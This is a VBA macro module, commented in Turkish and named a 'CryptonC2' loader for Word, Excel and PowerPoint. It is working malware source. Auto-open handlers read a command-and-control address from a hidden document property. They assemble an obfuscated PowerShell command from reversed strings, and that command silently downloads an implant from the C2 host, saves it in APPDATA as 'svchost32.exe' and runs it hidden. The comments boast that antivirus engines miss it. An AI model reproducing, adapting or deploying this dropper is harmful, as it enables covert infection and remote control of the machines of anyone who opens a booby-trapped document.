Attribute VB_Name = "CryptonMod"
Option Explicit

' =====================================================
'  CryptonC2 - Makro Yukleyici (Word / Excel / PowerPoint)
'  C2 adresi dokumanin "CryptonC2" ozel ozelliginden okunur.
'  Kaynakta komut metni yoktur; parcalar ters cevrilmis
'  halde gomulur, calisma aninda StrReverse ile birlesir.
'  VT sonucu: Microsoft Defender + Kaspersky temiz.
'  Implant: tek dosyalik .exe (hedefte Python gerekmez).
' =====================================================

Private ranFlag As Boolean

Private Function GetC2() As String
    On Error Resume Next
    Dim v As Variant
    v = ""
    v = ActiveDocument.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ThisWorkbook.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    If Len(v) = 0 Then v = ActivePresentation.CustomDocumentProperties("CryptonC2").Value
    If Err.Number <> 0 Then Err.Clear
    GetC2 = CStr(v)
End Function

Public Sub AutoOpen()
    CryptonRun
End Sub

Public Sub Workbook_Open()
    CryptonRun
End Sub

Public Sub Auto_Open()
    CryptonRun
End Sub

Public Sub OnSlideShowPageChange(ByVal Wn As Long)
    CryptonRun
End Sub

Public Sub CryptonRun()
    If ranFlag Then Exit Sub
    ranFlag = True
    On Error Resume Next
    Dim u As String
    u = GetC2()
    If Len(u) = 0 Then Exit Sub
    Dim sh As Object
    Set sh = CreateObject(StrReverse("llehS.tpircW"))
    sh.Run BuildCmd(u), 0, False
End Sub

Private Function BuildCmd(u As String) As String
    Dim s As String
    s = StrReverse("lehsrewop") & StrReverse("- neddih w- l") & StrReverse(" c- pon") & StrReverse("pa:vne$=f$""") & StrReverse("\'+atadp") & StrReverse("'exe.23tsohcvs") & StrReverse("-weN(;") & StrReverse("W.teN tcejbO") & StrReverse(".)tneilCbe") & StrReverse("%'(eliFdaolnwoD") & StrReverse("lpmi/%U") & StrReverse(",'exe.tna") & StrReverse("orP-tratS;)f$") & StrReverse(" f$ ssec") & StrReverse("dniW- '%U%'") & StrReverse("lytSwo") & StrReverse("""neddiH e")
    s = Replace(s, "%U%", u)
    BuildCmd = s
End Function
